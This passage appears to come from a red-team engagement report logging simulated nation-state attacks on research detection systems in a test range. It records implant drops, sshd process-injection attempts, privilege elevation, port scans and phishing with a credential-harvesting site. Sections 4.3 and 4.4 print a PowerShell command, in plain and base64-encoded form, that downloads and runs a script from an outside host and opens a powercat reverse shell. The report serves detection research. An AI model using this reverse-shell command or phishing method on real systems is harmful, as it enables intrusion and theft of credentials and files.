Due to limited time setting up the hosts on the BBN range and the last minute finishing of browser extension development, the end to end attack was not fully tested and did not work as intended. We tested the browser extension with a small test shellcode to verify that our shellcode could gain execution; however, we did not get a chance to run drakon in memory from the browser extension. We found that we were unable to load drakon into the browser extension’s memory. We will need to test this on the target hosts to determine what is going wrong. We were also unable to drop drakon to disk and execute it from the browser extension on Windows. We did not have this problem on Linux, and the same drakon binary ran without problem on our local test systems. Again, we need more testing to root cause this issue. The end result was that drakon did not successfully run, connect out, or self delete. The failed execution from the browser extension along with the leaked file on the disk and the executable crash should be detected though.

### 3.9.2 Event Log

- 1008 allstate.com, shellcode server no oc2 callback
- 1012 allstage.com, shellcode server no c2 callback
- 1014 allstage.com, shellcode server no oc2 callback
- switching to dropper, updating ip addresses
- dropper attack
- 1043 www.allstate.com browser extension (wrote file but failed to connect out)
- 1045 www.allstate.com browser extension (failed)
- 1046 www.allstate.com browser extension (failed)
- 1046 drakon implant executable is crashing on TA5.2 Windows $7 \times 64$

### 3.9.3 Addresses

- [eth0:940] 132.85.63.248:80 -> 128.55.12.167:8050 webserver
- [eth0:941] 135.84.161.202:80 -> 128.55.12.167:8051 shellcode_server
- [eth0:942] 221.205.132.182:80 -> 128.55.12.167:8052 drakon (failed)

### 3.9.4 Interactions

### 3.9.4.1 Files

- hJauWI01 file downloaded to disk

### 3.9.4.2 Connections

- exploit www.allstate.com
- Firefox: connection to $135.84 .161 .202: 80$

### 3.10201804121100 FiveDirections - Browser Extension w/ Drakon Dropper

Continued attack against FiveDirections by trying to exploit the target via the malicious pass manager browser extension in Firefox 54.0.1. The attacker tried to load drakon into the memory of the browser extension, but this was unsuccessful. So, the attacker resorted to writing the drakon implant executable to disk on the target upon exploiting the browser extension. Drakon failed to run from disk, and the file was left on disk after the failed attack.

### 3.10.1 Comments

Due to limited time setting up the hosts on the BBN range and the last minute finishing of browser extension development, the end to end attack was not fully tested and did not work as intended. We tested the browser extension with a small test shellcode to verify that our shellcode could gain execution; however, we did not get a chance to run drakon in memory from the browser extension. We found that we were unable to load drakon into the browser extension’s memory. We will need to test this on the target hosts to determine what is going wrong. We were also unable to drop drakon to disk and execute it from the browser extension on Windows. We did not have this problem on Linux, and the same drakon binary ran without problem on our local test systems. Again, we need more testing to root cause this issue. The end result was that drakon did not successfully run, connect out, or self delete. The failed execution from the browser extension along with the leaked file on the disk and the executable crash should be detected though.

### 3.10.2 Event Log

- 1113 www.allstate.com loaderdrakon browser extension (fail)
- 1114 www.allstate.com drakon dropper browser extension (fail)
- 1114 drakon implant executable is crashing on FiveDirections Windows $10 \times 64$

### 3.10.3 Addresses

- [eth0:940] 132.85.63.248:80 -> 128.55.12.167:8050 webserver
- [eth0:941] 135.84.161.202:80 -> 128.55.12.167:8051 shellcode_server
- [eth0:942] 221.205.132.182:80 -> 128.55.12.167:8052 drakon (failed)

### 3.10.4 Interactions

### 3.10.4.1 Files

- hJauWI01 file downloaded to disk

### 3.10.4.2 Connections

- exploit www.allstate.com
- Firefox: connection to 135.84 .161.202:80

### 3.10.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-23_564_1577_320_275.jpg)

### 3.1120180412 THEIA - Browser Extension w/ Drakon Dropper

Continued attack against THEIA by exploiting the target via the malicious pass manager browser extension in Firefox 54.0.1. The attacker had previously tried to load drakon into the memory of the browser extension on Windows, but this was unsuccessful. So, the attacker resorted to writing the drakon implant executable to disk on the target upon exploiting the browser extension. While noisier than the originally planned attack, this achieved the same purpose. The attacker was able to run micro apt from the target disk. Micro apt connected out to the micro C2 listener. The attacker then used micro apt to perform a portscan of the known hosts on the target network.

### 3.11.1 Comments

The goal of this attack was to resume the prior attack by injecting the file that was previously dropped to disk into the sshd process. From there, the hosts on the target network would be portscanned using the micro apt implant.

The plan did not work as expected because of process injection failing. The connection was left open from the previous attack and remained open. We used the browser extension to write the drakon implant executable to disk. It connected back, and we now had 2 open connections to the THEIA host, the first one from a few days ago running as a new process with root privileges and the second one running as a new process executed from disk with standard user privileges. We tried to load the file staged on disk into sshd process memory but could not do so due to issues we were having with process injection on the target machines during the engagement. We settled for writing micro apt to disk and elevating it as a new process with root privileges.

### 3.11.2 Event Log

- 1244 log
- 1244 www.gatech.edu loaderDrakon browser ext
- 1250 www.gatech.edu drakon browser ext
- 1251 whoami
- 1251 ps
- `12261 root (sshd)`

## UNCLASSIFIED

- 1253 inject /var/log/xdev 1226 (missed connect out)
- 1257 L3: cp /var/log/xdev wdev
- 1257 inject /var/log/wdev 1226 (missed connect out)
- 1303 putfile /tmp/memtrace.so
- 1309 inject multiple times (failed, sshd crash?)
- 1317 putfile /var/log/mail (micro)
- 1317 elevate /var/log/mail 149.52.198.23
- 1317 c2 connection
- 1326 rm mail
- 1326 quit

### 3.11.3 Addresses

- [eth0:894] 5.214.163.155:80 -> 128.55.12.167:8014 TRACE libdrakon.linux.x64.so (failed)
- [eth0:897] 146.153.68.151:80 -> 128.55.12.167:8017 THEIA loaderDrakon.linux.x64
- [eth0:898] 104.228.117.212:80 -> 128.55.12.167:8018 THEIA webserver
- [eth0:899] 141.43.176.203:80 -> 128.55.12.167:8019 THEIA shellcode_server
- [eth0:950] 149.52.198.23:80 -> 128.55.12.167:8060 THEIA micro

### 3.11.4 Interactions

### 3.11.4.1Connections

- exploit: www.gatech.edu 104.228.117.212:80
- Firefox: connection to 141.43.176.203:80

### 3.11.5 Interactions: gtcache (Drakon APT)

### 3.11.5.1 Files

- L2>cp xdev wdev
- L3>rm xdev (failed)
- L2>rm xdev
- L2>rm wdev
- L3>putfile ./deploy/archive/libdrakon.linux.x64.so_5.214.163.155 memtrace.so
- L2>putfile ./deploy/archive/microapt.linux.x64_149.52.198.23 mail
- L2>rm mail

### 3.11.5.2 Processes

- L3>inject/var/log/xdev 1226 (failed)
- L3>inject/var/log/wdev 1226 (failed)
- L3>inject /tmp/memtrace.so 1226 (failed)
- L3>inject /tmp/memtrace.so 13776 (failed)
- L3>inject /tmp/memtrace.so 14204 (failed)
- L3>inject /tmp/memtrace.so 14228 (failed)
- L2>elevate/var/log/mail

### 3.11.5.3Connections

- gtcache: connection to 146.153.68.151

### 3.11.6 Interactions: mail (Micro APT)

### 3.11.6.1 Connections

- exploit: www.gatech.edu 104.228.117.212:80
- Firefox: connection to 141.43.176.203:80
- gtcache: connection to 146.153.68.151
- APT>scan 128.55.12.73 226000
- APT>scan 128.55.12.166 226000
- APT>scan 128.55.12.67 226000
- APT>scan 128.55.12.67 30006000
- APT>scan 128.55.12.67 40006000
- APT>scan 128.55.12.141 221000
- APT>scan 128.55.12.141 10002000
- APT>scan 128.55.12.141 20003000
- APT>scan 128.55.12.141 30004000
- APT>scan 128.55.12.141 33883390
- APT>scan 128.55.12.110 221000
- APT>scan 128.55.12.110 2001000
- APT>scan 128.55.12.110 10003000
- APT>scan 128.55.12.110 30005000
- APT>scan 128.55.12.110 50006000
- APT>scan 128.55.12.110 226000
- APT>scan 128.55.12.118 226000
- APT>scan 128.55.12.10 226000
- APT>scan 128.55.12.1 226000
- APT>scan 128.55.12.55 226000

### 3.11.7 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-25_377_1639_1697_244.jpg)

### 3.12201804121300 TRACE - Browser Extension w/ Drakon Dropper

Tried to continue the attack against TRACE Ubuntu 14.04 but failed to do so. The attacker tried to exploit the target via the malicious pass manager browser extension installed in Firefox 54.0.1. Firefox browsed to the malicious website and then immediately locked up. The attacker never received a connection to the operator console.

### 3.12.1 Comments

We tried to attack TRACE using the password manager browser extension but were unable to make it that far. Firefox seemed to hang during the attack, and we never received a connection back to the operator console. We reached out to BBN about rebooting the TRACE host and waited until the next day to try the attack again.

### 3.12.2 Addresses

- [eth0:890] 145.199.103.57:80 -> 128.55.12.167:8010 webserver 1
- [eth0:898] 104.228.117.212:80 -> 128.55.12.167:8018 webserver 2

### 3.12.3 Event Log

- 13:36 www.allstate.com drakon browser extension
- 13:36 Firefox seems to hang when we try to exploit it

### 3.12.4 Interactions

### 3.12.4.1Connections

- exploit www.allstate.com

### 3.13201804121400 CADETS - Nginx Backdoor w/ Drakon In-Memory

The attacker continued the attack against CADETS by once again exploiting Nginx with a malformed HTTP request. This exploit once again resulted in a drakon implant running in memory of Nginx with a shell connected via HTTP to the operator console. The attacker downloaded the micro apt implant and tried to elevate it. This was unsuccessful multiple times, so the attacker downloaded drakon implant executable to the target disk and executed it with elevate privileges, resulting in a new drakon implant process with root privileges connecting out to the operator console. The attacker then downloaded and tried to elevate the micro apt implant a few more times, which still failed. As a backup, the attacker simply executed the micro apt implant without root privileges. The micro apt implant connected out to the micro apt listener for C2. The attacker used micro to portscan multiple targets on the network to recon those targets vulnerable attach surface. The attacker left the operator console connection open.

### 3.13.1 Comments

The previous 2 attacks were meant to persist with an open connection but failed to do so because of process injection failure. As a result, process injection was not attempted again at this time. Instead, we tried to use process elevation with root privileges of the micro apt implant. For reasons unknown at this point, we could not elevate (privilege escalate) the micro apt implant on the CADETS host despite being able to elevate the drakon implant. After several tries, we finally gave up and just ran the micro apt as the normal user in order to perform network recon using port scans. This is unfortunate as these actions were easy to detect by the TC performers.

### 3.13.2 Event Log

- 1400 http_post shell F1
- 1402 putfile tmux-1002
- 1408 rm tmux-1002
- execfile /tmp/test
- 1437 scans micro
- 1438 quit

### 3.13.3 Addresses

- `[eth0:920] 25.159.96.207:80 -> 128.55.12.167:8040 webserver`
- `[eth0:921] 76.56.184.25:80 -> 128.55.12.167:8041 shellcode_server`
- `[eth0:922] 155.162.39.48:80 -> 128.55.12.167:8042 loaderDrakon`
- `[eth0:923] 198.115.236.119:80 -> 128.55.12.167:8043 libdrakon (failed)`
- `[eth0:924] 53.158.101.118:80 -> 128.55.12.167:8044 drakon`
- `[eth0:952] 98.15.44.232:80 -> 128.55.12.167:8062 micro (failed)`
- `[eth0:953] 192.113.144.28:80 -> 128.55.12.167:8063 micro 2 (sendmail)`

### 3.13.4 Interactions: firefox/XIM (Drakon APT)

### 3.13.4.1 Files

- F1>rm grain
- F1>rm vUGefai (failed)
- F1>putfile ./deploy/archive/microapt.freebsd.x64_98.15.44.232 tmux-1002
- F1>rm tmux-1002
- F1>putfile ./deploy/archive/microapt.freebsd.x64_98.15.44.232 minions
- F1>putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 font
- F1>elevate /tmp/font
- F1>rm font
- F1>putfile ./deploy/archive/drakon.freebsd.x64_53.158.101.118 XIM
- rm vUGefai (failed)
- F2>rm minion
- F2>rm XIM
- F2>putfile ./deploy/archive/microapt.freebsd.x64_98.15.44.232 netlog
- F2>rm netlog
- F2>putfile ./deploy/archive/microapt.freebsd.x64_192.113.144.28 sendmail
- F2>rm sendmail
- F2>putfile ./deploy/archive/microapt.freebsd.x64_192.113.144.28 main
- F2>rm main
- F2>putfile ./deploy/archive/microapt.freebsd.x64_192.113.144.28 test
- F2>rm test

### 3.13.4.2 Processes

- F1>elevate /tmp/tmux-1002 (failed)
- F1>elevate /tmp/tmux-1002 (failed)
- F1>elevate /tmp/tmux-1002 (failed)
- F1>elevate /tmp/minions (failed)
- F1>elevate /tmp/minions (failed)
- F1>elevate /tmp/font (failed)
- F1>elevate /tmp/XIM (failed)
- F1>elevate /tmp/XIM
- F2>elevate /var/log/netlog (failed)
- F2>elevate / var/log/sendmail (failed)
- F2>elevate /var/log/sendmail (failed)
- F2>elevate /tmp/main (failed)
- F2>elevate main (failed)
- F2>elevate /tmp/test (failed)
- F2>elevate /tmp/test (failed)
- F2>elevate /tmp/test (failed)
- F2>execfile /tmp/test

### 3.13.4.3Connections

- exploit: connection on port 80 from 25.159.96.207
- nginx: connection to 76.56.184.25:80
- nginx: connection to $155.162 .39 .48: 80$
- XIM: connection to 53.158.101.118:80

### 3.13.5 Interactions: sendmail (Micro APT)

### 3.13.5.1 Connections

- sendmail: connection to 192.113.144.28:80
- APT>scan 128.55.12.166 226000
- APT>scan 128.55.12.67 226000
- APT>scan 128.55.12.141 226000
- APT>scan 128.55.12.110 226000
- APT>scan 128.55.12.118 226000
- APT>scan 128.55.12.10 226000
- APT>scan 128.55.12.1 226000
- APT>scan 128.55.12.55 226000

### 3.13.6 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-29_1874_1313_296_247.jpg)

### 3.1420180413 CADETS - Nginx Backdoor w/ Drakon In-Memory

Finished attack against CADETS FreeBSD by trying to inject into sshd one last time, which failed. Connected to a left open connection from the previous attack then disconnected it. Re-exploited Nginx with an HTTP request, once again resulting in a new drakon implant running in Nginx memory. The drakon implant connected out to the operator console for C 2 . The attacker downloaded the drakon

## UNCLASSIFIED

implant executable and library to disk. The drakon implant executable was ran from disk, resulting in a new drakon process with root privileges and a new connection to the operator console. The attacker then used the root drakon implant to try to inject into sshd once again but failed.

### 3.14.1 Comments

We tried one last time to get injection to work on CADETS. Our working theory was that there was some conflict with our elevate code and CADETS, so we built a version of the process injection module which would not perform a privilege escalation. This would need to be done before trying to inject the drakon implant into the target process. The new module did not work, and injection failed multiple times without the CADETS host crashing. Eventually, the sshd process became unresponsive and needed to be restarted.

### 3.14.2 Event Log

- 09:04 reconnect to open connection
- 09:04 whoami
- 09:06 quit
- 09:07 http post nc -s 25.159.96.207 128.55.12.73 80
- 09:07 shell F1
- 09:10 putfile ./deploy/archive/drakon.freebsd.x64_53.158.101.118 pEja72mA
- 09:11 putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 eWq10bVcx
- 09:12 elevate pEja72mA
- 09:12 connection F2
- 09:12 console F2
- 09:12 whoami
- 09:13 ps
- `root 206910.00 .0179486088 - Ss 18:34 0:00.41 /usr/sbin/sshd`
- 09:14 ps
- 09:15 inject
- inject
- inject
- crash

### 3.14.3 Addresses

- [eth0:920] 25.159.96.207:80 -> 128.55.12.167:8040 webserver
- [eth0:921] 76.56.184.25:80 -> 128.55.12.167:8041 shellcode_server
- [eth0:922] 155.162.39.48:80 -> 128.55.12.167:8042 loaderDrakon.freebsd.x64
- [eth0:923] 198.115.236.119:80 -> 128.55.12.167:8043 libdrakon.freebsd.x64
- [eth0:924] 53.158.101.118:80 -> 128.55.12.167:8044 drakon.freebsd.x64

### 3.14.4 Interactions

### 3.14.4.1 Files

- F1>putfile ./deploy/archive/drakon.freebsd.x64_53.158.101.118 pEja72mA
- F1>putfile ./deploy/archive/libdrakon.freebsd.x64.so_198.115.236.119 eWq10bVcx
- $\mathrm{F} 2>\mathrm{cp}$ eWq10bVcx memhelp.so
- F2>cp memhelp.so eraseme
- F2>cp eraseme done.so

### 3.14.4.2 Processes

- F1>elevate /tmp/pEja72mA
- F2>inject /tmp/memhelp.so 20691
- F2>inject eraseme 20691
- F2>inject /tmp/done.so 20691

### 3.14.4.3Connections

- exploit: connection on port 80 from 25.159.96.207
- nginx: connection to 78.205.235.65:80
- nginx: connection to 155.162.39.48:80
- pEja72mA: connection to 53.158.101.118:80
- sshd: connection to 198.115.236.119:80

### 3.14.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-31_1095_1494_1125_257.jpg)

### 3.15201804131200 TRACE - Pine Backdoor w/ Drakon Dropper

Continued attack against TRACE by exploiting the target via the malicious pass manager browser extension in Firefox 54.0.1. The attacker had previously tried to load drakon into the memory of the browser extension on Windows, but this was unsuccessful. So, the attacker resorted to writing the

## UNCLASSIFIED

drakon implant executable to disk on the target upon exploiting the browser extension. While noisier than the originally planned attack, this achieved the same purpose. The attacker was able to run micro apt from the target disk. Micro apt connected out to the micro C2 listener. The attacker then used micro apt to perform a portscan of the known hosts on the target network; however, the portscan found no open ports when run from the TRACE host.

### 3.15.1 Comments

The goal of this attack was to resume the prior attack by injecting the file that was previously dropped to disk into the sshd process. From there, the hosts on the target network would be portscanned using the micro apt implant.

The plan did not work as expected because of process injection failing. We used the browser extension to write the drakon implant executable to disk. It connected back, and we now had an open connection to the TRACE host from executed from disk with standard user privileges. We tried to load the file staged on disk into sshd process memory but could not do so due to issues we were having with process injection on the target machines during the engagement. We settled for writing micro apt to disk and executing it. We were unable to elevate micro because after the TRACE host was rebooted the day before we did not get a chance to reinstall the elevate driver. The lack of root privileges might be why the portscan did not work as expected, but we need to test to root cause the issue.

### 3.15.2 Event Log

- 1243 browse to allstate.com
- 1243 shell L1
- 1243 ps
- 1810 1 root (sshd)
- 1246 ztmp
- 1246 elevate ztmp
- 1247 execfile
- 1248 micro callback
- 1248 micro portscan
- 1251 rm /tmp/ztmp
- 1253 netrecon 8064

### 3.15.3 Addresses

- [eth0:890] 145.199.103.57:80 -> 128.55.12.167:8010 TRACE webserver
- [eth0:891] 61.130.69.232:80 -> 128.55.12.167:8011 TRACE shellcode_server
- [eth0:892] 2.233.33.52:80 -> 128.55.12.167:8012 TRACE loaderDrakon.linux.x64
- [eth0:893] 180.156.107.146:80 -> 128.55.12.167:8013 TRACE drakon.linux.x64
- [eth0:894] 5.214.163.155:80 -> 128.55.12.167:8014 TRACE libdrakon.linux.x64.so
- [eth0:895] 45.26.25.240:80 -> 128.55.12.167:8015 TRACE netrecon
- [eth0:896] 161.116.88.72:80 -> 128.55.12.167:8016 THEIA drakon.linux.x64
- [eth0:897] 146.153.68.151:80 -> 128.55.12.167:8017 THEIA loaderDrakon.linux.x64
- [eth0:898] 104.228.117.212:80 -> 128.55.12.167:8018 THEIA webserver
- [eth0:899] 141.43.176.203:80 -> 128.55.12.167:8019 THEIA shellcode_server
- [eth0:950] 149.52.198.23:80 -> 128.55.12.167:8060 THEIA micro
- [eth0:951] 162.66.239.75:80 -> 128.55.12.167:8061 TRACE micro
- [eth0:954] 17.146.0.252:80 -> 128.55.12.167:8064 TRACE netrecon 2

### 3.15.4 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-33_811_1386_558_262.jpg)

## 4 Common Threat

This section consists of details on the Nation State attacks. They are listed in the following table.

| Date | Time | Target | Tool | Description |
| --- | --- | --- | --- | --- |
| 2018-04-06 | 1500 | CADETS | E-mail | E-mail Server |
| 2018-04-06 | 1500 | ClearScope | E-mail | Phishing E-mail Link |
| 2018-04-09 | 1400 | TA5.2 | Excel | Phishing E-mail with Malicious Excel Macro |
| 2018-04-09 | 1500 | FiveDirections | Excel | Phishing E-mail with Malicious Excel Macro |
| 2018-04-10 | 1200 | TRACE | E-mail | Phishing E-mail Link |
| 2018-04-10 | 1300 | THEIA | E-mail | Phishing E-mail Link |
| 2018-04-10 | 1400 | TA5.2 | E-mail | Phishing E-mail Link |
| 2018-04-13 | 1400 | THEIA | Executable | Phishing E-mail Executable |
| 2018-04-13 | 1400 | TRACE | Executable | Phishing E-mail Executable |
| 2018-04-13 | 1500 | FiveDirections | Executable | Phishing E-mail Executable |
| 2018-04-13 | 1500 | TA5.2 | Executable | Phishing E-mail Executable |

### 4.1201804061500 CADETS - E-mail Server

The attacker sent multiple phishing e-mails by connecting to the postfix server hosted on CADETS.

### 4.1.1 Comments

While we did not attack CADETS directly as the common threat attacker, CADETS was indirectly involved in all of the phishing e-mail attacks as CADETS hosted the postfix e-mail server used by the Bovia hosts. We sent the phishing e-mails to the various target users by connecting to the CADETS e-mail server on port 25. Unlike the e-mails sent internally, our e-mails impersonated Bovia and Bovia users while using external IP addresses. If these attacks were detected on CADETS, they could have possibly prevented the phishing e-mails from being delivered to the targeted users. We weren’t expecting CADETS to monitor and validate e-mails but were curious if the unexpected connections would be detected amongst all of the spam we sent to the performers.

### 4.1.2 Event Log

4.1.2.1 ClearScope 20180406

- 14:40 Sent e-mail to bob@bovia without link from 62.83.155.175 (ClearScope)
- 15:02 Sent e-mail to bob@bovia with link from 62.83.155.175 (ClearScope)

### 4.1.2.2 Windows 20180409

- 13:19 Send e-mail from Bob to Charles from 62.83.155.175 (FiveDirections)
- 14:19 Send e-mail from Bob to Henry from 62.83.155.175 (TA5.2 Windows)

### 4.1.2.3 Linux 20180410

- 12:28 Phishing email to everyone@bovia.com from Bob from 62.83.155.175 (THEIA/TRACE)

### 4.1.3 Addresses

- [eth0:807] 62.83.155.175:80 -> 128.55.12.167:8007 phishing attack

### 4.1.4 Interactions

### 4.1.4.1 Connections

- Connection from 62.83.155.175 on port 25.

### 4.1.5 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-35_811_1077_313_262.jpg)

### 4.2201804061500 ClearScope - Phishing E-mail Link

### 4.2.1 Summary

The attacker ran an attack against ClearScope. The attacker found the e-mail address of the phone user, bob@bovia.com, previously from a data dump from a hacked website. The attacker sent a phishing email to Bob impersonating the Bovia Company Benefits Open Enrollment group. The phishing e-mail included a link to a website hosted at www.nasa.ng, address 208.75.117.3:80. The website hosted a form asking for name, e-mail address, and password. The user unfortunately clicked on the link, entered the requested information, and submitted it. The results were sent back to www.foo1.com, address 208.75.117.2:80. The attacker now has access to Bob’s e-mail account, including contact information for other Bovia company employees.

### 4.2.2 Comments

The attack mostly worked as expected. The first e-mail sent included the phishing link as plain text, but the Android phone did not display it as a clickable link. We updated the e-mail and resent it, this time with a clickable link. We sent the phishing email to the ClearScope user by connecting to the CADETS email server.

### 4.2.3 Event Log

- 14:40 Sent e-mail to bob@bovia without link from 62.83.155.175 (ClearScope)
- 15:02 Sent e-mail to bob@bovia with link from 62.83.155.175 (ClearScope)
- 15:05 click the link
- 15:05 Connect to www.nasa.ng (208.75.117.3)
- 15:15 enter creds and submit
- 15:15 Connect to www.foo1.com (208.75.117.2)
- 15:17 Refresh
- 15:17 Connect to www.foo1.com (208.75.117.2)

### 4.2.4 Addresses

- [eth0:807] 62.83.155.175:80 -> 128.55.12.167:8007 phishing attack
- www.nasa.ng (208.75.117.3)
- www.foo1.com (208.75.117.2)

### 4.2.5 Interactions

### 4.2.5.1 Files

- F1>putfile ./deploy/archive/drakon.freebsd.x64_139.123.0.113 /tmp/vUgefal

### 4.2.5.2 Connections

- www.nasa.ng (208.75.117.3)
- www.foo1.com (208.75.117.2)

### 4.2.6 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-36_773_1060_1082_275.jpg)

### 4.3201804091400 TA5.2 - Phishing E-mail Link

The attacker targeted TA5.2 Windows using e-mail phishing and Excel spreadsheet macro with powershell. The attacker used information gathered from the Bob user’s e-mail account to send phishing e-mails to other employees. The e-mail included a spreadsheet attachment with an encoded powershell command. The powershell command downloaded a powershell script and executed it, resulting in a new connection out for a remote command shell. The attacker now had a shell to the machine. The attacker ran many commands to survey the target, including reading the hosts file and several personal files.

```
PS C:\Users\user> $command = {(New-Object
Net.WebClient).downloadfile('http://208.75.117.5/update.ps1',
'C:\programdata\
update.ps1'); . C:\\programdata\\update.ps1; powercat -c 208.75.117.6-p 80 -
e cmd.exe}
PS C:\Users\user> $bytes = [Text.Encoding]::Unicode.GetBytes($command)
PS C:\Users\user> $encCmd = [Convert]::ToBase64String($bytes)
PS C:\Users\user> $encCmd
KABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4AZABvA
HcAbgBsAG8AYQBkAGYAaQBsAGUAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADgALgA3ADUALgAxADEANw
AuADUALwB1AHAAZABhAHQAZQAuAHAAcwAxACcALAAgACcAQwA6AFwAcAByAG8AZwByAGEAbQBkAGE
AdABhAFwAdQBwAGQAYQB0AGUALgBwAHMAMQAnACkAOwAgAC4AIABDADoAXABcAHAAcgBvAGcAcgBh
AGOAZABhAHQAYQBcAFwAdQBwAGQAYQBOAGUALgBwAHMAMQA7ACAAcABvAHcAZQByAGMAYQBOACAAL
QBjACAAMgAwADgALgA3ADUALgAxADEANwAuADYAIAAtAHAAIAA4ADAAIAAtAGUAIABjAGOAZAAuAG
UAeABlAA==
```

### 4.3.1 Comments

The attack worked as expected. The user opened the spreadsheet, and the macro ran the powershell command, resulting in a shell on the target. Unfortunately, when we dumped the entire registry, the screen buffer ran over and we lost the attack history. Ran commands like tasklist, hostname, whoami, dir, and type to dump files. The attack was very similar to the one in 20180409_1500_fivedirections.md.

### 4.3.2 Event Log

- Prepared BoviaBenefitsOE.xlsm attachment with IP and port connect back
- python -m SimpleHTTPServer 2525 (208.75.117.5 80)
- nc -I 2526
- 13:38 TA52-1 windows is inaccessible, is it down?
- 14:19 Send e-mail from Bob to Henry
- 14:20 connect back from excel spreadsheet, powercat connection
- second connect back

### 4.3.3 Interactions

### 4.3.3.1 Files

- BoviaBenefitsOE.xlsm
- update.ps1
- C:>del update.ps1

### 4.3.3.2 Connections

- Connect out to 208.75.117.5 to download update.ps1

### 4.4201804091500 FiveDirections - Phishing E-mail w/ Excel Macro

Common Threat attacked FiveDirections using e-mail phishing and Excel spreadsheet macro with powershell. The attacker used information gathered from the Bob user’s e-mail account to send phishing e-mails to other employees. The e-mail included a spreadsheet attachment with an encoded powershell command. The powershell command downloaded a powershell script and executed it, resulting in a new connection out for a remote command shell. The command was not executed as expected. The user saw the command in the macro and ran it manually from a command shell. The
attacker now had a shell to the machine. The attacker ran many commands to survey the target, including reading the hosts file and several personal files.

```
PS C:\Users\user> $command = {(New-Object
Net.WebClient).downloadfile('http://208.75.117.5/update.ps1',
'C:\programdata\
update.ps1'); . C:\\programdata\\update.ps1; powercat -c 208.75.117.6 -p 80 -
e cmd.exe}
PS C:\Users\user> $bytes = [Text.Encoding]::Unicode.GetBytes($command)
PS C:\Users\user> $encCmd = [Convert]::ToBase64String($bytes)
PS C:\Users\user> $encCmd
KABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4AZABvA
HcAbgBsAG8AYQBkAGYAaQBsAGUAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADgALgA3ADUALgAxADEANw
AuADUALwB1AHAAZABhAHQAZQAuAHAAcwAxACcALAAgACcAQwA6AFwAcAByAG8AZwByAGEAbQBkAGE
AdABhAFwAdQBwAGQAYQB0AGUALgBwAHMAMQAnACkAOwAgAC4AIABDADoAXABcAHAAcgBvAGcAcgBh
AGOAZABhAHQAYQBCAFwAdQBwAGQAYQBOAGUALgBwAHMAMQA7ACAAcABvAHcAZQByAGMAYQBOACAAL
QBjACAAMgAwADgALgA3ADUALgAxADEANwAuADYAIAAtAHAAIAA4ADAAIAAtAGUAIABjAGOAZAAuAG
UAeABlAA==
```

### 4.4.1 Comments

The attack failed to work as originally intended. Even with macros enabled, for some reason the powershell command did not execute automatically when the spreadsheet was opened. As this was tested successfully on Windows 10 previously, there must have been some conflict or overlooked setting with the FiveDirections host. We noticed during the test that the operating system’s path environment variable was broken so that no commands could be run from command line. This included utilities like ping, ftp, etc. We fixed the broken path, but still, the powershell command did not execute from Excel. Finally, we copied the encoded string into a command shell and ran it manually. We instantly got a shell and then had access. This wasn’t an issue on the TA5.2 Windows host, which successfully launch the powershell script from the Excel macro on the first try.

### 4.4.2 Event Log

- Prepared BoviaBenefitsOE.xlsm attachment with IP and port connect back
- python -m SimpleHTTPServer 2525 (208.75.117.5 80)
- nc -I 2526
- 13:19 Send e-mail from Bob to Charles (68.
- 13:38 Failed to load e-mail client on FAROS
- 13:38 TA52-1 windows is inaccessible, is it down?
- 13:49 5D is missing ping, ftp
- 14:49 Opened spreadsheet again, connect out did not occur
- 15:07 Manually ran powershell command and got connection back, ran this:
powershell -nop -ep bypass -encodedCommand KABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBlAG4AdAApAC4AZABvA HcAbgBsAG8AYQBkAGYAaQBsAGUAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADgALgA3ADUALgAxADEANw AuADUALwB1AHAAZABhAHQAZQAuAHAAcwAxACcALAAgACcAQwA6AFwAcAByAG8AZwByAGEAbQBkAGE AdABhAFwAdQBwAGQAYQB0AGUALgBwAHMAMQAnACkAOwAgAC4AIABDADoAXABcAHAAcgBvAGcAcgBh AGOAZABhAHQAYQBCAFwAdQBwAGQAYQBOAGUALgBwAHMAMQA7ACAAcABvAHcAZQByAGMAYQBOACAAL QBjACAAMgAwADgALgA3ADUALgAxADEANwAuADYAIAAtAHAAIAA4ADAAIAAtAGUAIABjAGOAZAAuAG UAeABlAA==
- 15:42 Exit

### 4.4.3 Interactions

### 4.4.3.1 Files

- BoviaBenefitsOE.xlsm
- update.ps1
- C:>type C:
- C:>mkdir mydocs
- C:>rmdir mydocs
- C:>type Document.rtf
- C:>type MissleAlert.rtf
- C:>type trains.rtf
- C:>del BoviaBenefitsOE.xlsm

### 4.4.3.2 Processes

- C:>taskkill /PID 8744 /F

### 4.4.3.3 Connections

- Connect out to 208.75.117.5 to download update.ps1

### 4.4.4 Graph

![](images33e2adaf-9904-4366-97ec-b16a87e9e2a1-39_587_1640_1263_247.jpg)

### 4.5201804101200 TRACE - Phishing E-mail Link

The attacker ran an attack against TRACE and THEIA. The attacker got the e-mail addresses of the Bovia employees from the successful phishing attack against the Bob user (ClearScope). The attacker sent a phishing e-mail to others impersonating Bob. The phishing e-mail included a link to a website hosted at www.nasa.ng, address 208.75.117.3:80, the same link that was used on ClearScope and Bob to initially start the attack. The website hosted a form asking for name, e-mail address, and password. The user unfortunately clicked on the link, entered the requested information, and submitted it. The results were sent back to www.foo1.com, address 208.75.117.2:80. The attacker now has access to George’s e-mail account, including contact information for other Bovia company employees.

### 4.5.1 Comments

The attack worked as expected. We sent the phishing email to the TRACE user by connecting to the CADETS e-mail server.

### 4.5.2 Event Log

- 12:28 Phishing email to everyone@bovia.com
- 12:30 TRACE open email
- click the link
- Connect to www.nasa.ng (208.75.117.3)
- enter creds and submit
- Connect to www.foo1.com (208.75.117.2)

### 4.5.3 Addresses

- [eth0:807] 62.83.155.175:80 -> 128.55.12.167:8007 phishing attack
